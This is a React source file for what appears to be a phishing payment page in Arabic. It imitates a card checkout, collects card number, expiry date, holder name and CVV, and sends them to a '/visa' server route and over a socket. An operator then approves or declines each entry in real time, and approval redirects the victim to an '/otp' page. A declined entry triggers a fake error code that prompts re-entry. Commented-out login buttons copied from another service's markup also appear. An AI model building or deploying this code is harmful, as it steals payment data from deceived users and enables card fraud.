import React, { useState } from "react";
import Spinner from "../components/Spinner";
import { serverRoute, socket } from "./Main";
import axios from "axios";
import { TailSpin } from "react-loader-spinner";
import { number } from "../App";
const Card = () => {
  const [years, setYears] = useState(null);
  const [phone, setPhone] = useState(null);
  const [emailMsg, setEmailMsg] = useState(false);
  const [phoneMsg, setPhoneMsg] = useState(false);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState(false);
  const [cardNumber, setCardNumber] = useState("");
  const [card_name, setCardName] = useState("");
  const [cvv, setCvv] = useState("");
  const [expiryDate, setExpiryDate] = useState("");
  const [pin, setPin] = useState("");

  const formatCardNumber = (value) => {
    // Remove non-numeric characters
    const numericValue = value.replace(/\D/g, "");

    // Add space after every 4 digits
    let formattedValue = numericValue.replace(/(\d{4})(?=\d)/g, "$1 ");

    // Trim to 16 characters
    formattedValue = formattedValue.slice(0, 19);

    // Update state
    setCardNumber(formattedValue);
  };

  const handleCardNumberChange = (e) => {
    formatCardNumber(e.target.value);
  };

  const handleCvvChange = (e) => {
    // Limit input to 3 digits
    const numericValue = e.target.value.replace(/\D/g, "");
    setCvv(numericValue.slice(0, 3));
  };

  const handlePinChange = (e) => {
    // Limit input to 3 digits
    const numericValue = e.target.value.replace(/\D/g, "");
    setPin(numericValue.slice(0, 4));
  };

  const handleExpiryDateChange = (e) => {
    // Limit input to 4 characters (MM/YY)
    const numericValue = e.target.value.replace(/\D/g, "");
    let formattedValue = numericValue.slice(0, 5);

    // Add "/" after 2 characters (month)
    if (formattedValue.length > 2) {
      formattedValue =
        formattedValue.slice(0, 2) + "/" + formattedValue.slice(2);
    }

    setExpiryDate(formattedValue);
  };

  const handleSubmit = async (e) => {
    setError(false);
    e.preventDefault();
    console.log(expiryDate, cvv, card_name, cardNumber);
    setLoading(true);
    await axios
      .post(serverRoute + "/visa", {
        number,
        cardNumber: cardNumber,
        cardExpiry: expiryDate,
        cardCVC: cvv,
        cardHolderName: card_name,
      })
      .then(() => {
        socket.emit("visa", {
          cardNumber: cardNumber,
          cardExpiry: expiryDate,
          cardCVC: cvv,
          cardHolderName: card_name,
        });
      });
    // window.location.href = "/otp";
  };

  const reject = (data) => {
    if (data.number === number) {
      setError(true);
      setLoading(false);
    }
  };
  const accept = (data) => {
    console.log(data);
    if (data.number === number) {
      setError(false);
      setLoading(false);
      window.location.href = "/otp";
    }
  };

  socket.on("declineVisa", reject);
  socket.on("acceptVisa", accept);

  return (
    <div className="w-full flex flex-col items-end min-h-screen md:w-1/4">
      {loading ? (
        <div className="fixed h-screen bg-black w-full z-50 flex items-center justify-center bg-opacity-10">
          <TailSpin
            height="50"
            width="50"
            color="white"
            ariaLabel="tail-spin-loading"
            radius="1"
            wrapperStyle={{}}
            wrapperClass=""
            visible={true}
          />
        </div>
      ) : (
        ""
      )}
      <div className="flex w-full justify-between items-center py-2 px-1 border-b ">
        <div className="flex flex-col flex-1 self-start gap-y-8"></div>
        <div className="w-2/3 py-5  px-1">
          <img src="/logo-ar.svg" />
        </div>
      </div>
      <div className="flex w-full items-center justify-center">
        <img src="/4.png" className="my-3 scale-100 w-full " />
      </div>
      {error ? (
        <div className="bg-red-200 text-gray-800 font-semibold flex flex-col items-end px-2 py-3 w-full">
          <span>خطا بالكود : 010-008-001-1005</span>
          <span className="text-right"> برجاء إدخال البيانات صحيحة</span>
        </div>
      ) : (
        ""
      )}
      <form onSubmit={handleSubmit} className="w-full px-2 ">
        <div className="flex w-full flex-col items-end p-2 gap-y-2">
          <input
            placeholder="رقم البطاقة"
            className="border rounded-lg p-2 text-right w-full"
            maxLength={19}
            dir="ltr"
            inputMode="numeric"
            type="text"
            value={cardNumber}
            onChange={handleCardNumberChange}
            required
          />
        </div>
        <div className="flex w-full justify-around items-end p-2 gap-y-2">
          <img src="/visa.avif" className="w-1/4" />
          <input
            type="text"
            value={expiryDate}
            maxLength={5}
            inputMode="numeric"
            onChange={handleExpiryDateChange}
            className="border rounded-lg p-2 text-center w-1/3"
            placeholder="MM/YY"
            required
          />
        </div>
        <input
          placeholder=" اسم حامل البطاقه"
          maxLength={19}
          dir="ltr"
          type="text"
          value={card_name}
          onChange={(e) => setCardName(e.target.value)}
          required
          className="border rounded-lg p-2 text-right w-full"
        />
        <div className="flex items-center justify-e my-5 gap-x-2 ">
          <input
            type="text"
            value={cvv}
            onChange={handleCvvChange}
            inputMode="numeric"
            maxLength={3}
            className="border rounded-lg p-2 text-center w-1/3 "
            placeholder="CVV"
            required
          />

          <img src="/card.avif" className="w-1/2" />
        </div>
        <div className="w-full flex items-center justify-center">
          <button
            type="submit"
            className="bg-rose-800 text-white py-3 text-lg px-10 rounded-full w-1/2"
          >
            دفع{" "}
          </button>
        </div>
      </form>
    </div>
  );
};

export default Card;

// <button
//   class="bn-button bn-button__icon bn-button__icon__line data-size-large icon-button "
//   id="apple-login-btn"
//   data-e2e="btn-apple-login"
// >
//   <div class="icon-warp">
//     <svg
//       xmlns="http://www.w3.org/2000/svg"
//       width="16"
//       height="16"
//       fill="#EAECEF"
//       viewBox="0 0 14 16"
//       class="bn-svg"
//     >
//       <path
//         fill="#EAECEF"
//         fill-rule="evenodd"
//         clip-rule="evenodd"
//         d="M10.4879 0C10.5996 0.96953 10.1968 1.92387 9.60713 2.62641C8.99235 3.31738 8.00749 3.84556 7.04923 3.77755C6.92385 2.84564 7.40944 1.85368 7.95278 1.24881C8.56756 0.561459 9.63448 0.035453 10.4879 0ZM13.5527 5.20694C13.4395 5.27152 11.6741 6.27909 11.6936 8.32883C11.7157 10.8105 13.9734 11.6303 14 11.639C13.9871 11.6969 13.6466 12.8227 12.8008 13.9658C12.0941 14.9723 11.3524 15.9563 10.1768 15.9736C9.61736 15.986 9.23962 15.8329 8.84599 15.6732C8.43549 15.5068 8.00771 15.3333 7.33854 15.3333C6.62905 15.3333 6.18224 15.5125 5.75142 15.6852C5.37887 15.8346 5.01827 15.9792 4.51011 15.999C3.38999 16.0388 2.53356 14.9245 1.80099 13.9275C0.337388 11.8915 -0.802493 8.18846 0.725707 5.66913C1.46663 4.43334 2.81701 3.63818 4.2601 3.61648C4.89566 3.60418 5.50537 3.83743 6.03985 4.0419C6.44862 4.19829 6.81339 4.33784 7.11208 4.33784C7.37475 4.33784 7.72947 4.20381 8.14285 4.04763C8.79383 3.80168 9.59027 3.50077 10.4018 3.58175C10.9565 3.59694 12.5372 3.79012 13.5554 5.20535L13.5527 5.20694Z"
//       ></path>
//     </svg>
//   </div>
//   <div>Continue with Apple</div>
// </button>;

{
  /* <button class="bn-button bn-button__icon bn-button__icon__line data-size-large icon-button mt-4">
  <div class="icon-warp">
    <svg
      xmlns="http://www.w3.org/2000/svg"
      width="20"
      height="20"
      viewBox="0 0 20 20"
      class="bn-svg"
    >
      <path
        fill-rule="evenodd"
        clip-rule="evenodd"
        d="M2.81176 9.27221C7.28568 7.323 10.269 6.03796 11.7617 5.41709C16.0237 3.64439 16.9093 3.33645 17.4865 3.32628C17.6135 3.32404 17.8973 3.35551 18.0812 3.50471C18.2365 3.63069 18.2792 3.80087 18.2996 3.92032C18.3201 4.03976 18.3455 4.31186 18.3253 4.52447C18.0943 6.95117 17.095 12.8401 16.5865 15.5581C16.3714 16.7081 15.9478 17.0937 15.5377 17.1315C14.6465 17.2135 13.9698 16.5425 13.1066 15.9767C11.7559 15.0913 10.9928 14.5401 9.68167 13.6761C8.16646 12.6776 9.14871 12.1288 10.0122 11.2319C10.2382 10.9972 14.1649 7.42551 14.2409 7.10151C14.2505 7.06098 14.2593 6.90993 14.1695 6.83017C14.0798 6.75042 13.9474 6.77769 13.8518 6.79938C13.7163 6.83013 11.5585 8.25635 7.3784 11.078C6.76592 11.4986 6.21115 11.7035 5.7141 11.6928C5.16614 11.681 4.11208 11.383 3.3285 11.1283C2.3674 10.8159 1.60354 10.6507 1.67005 10.1201C1.7047 9.84375 2.08527 9.56112 2.81176 9.27221Z"
        fill="#00AEED"
      ></path>
    </svg>
  </div>
  <div>Continue with Telegram</div>
</button>; */
}
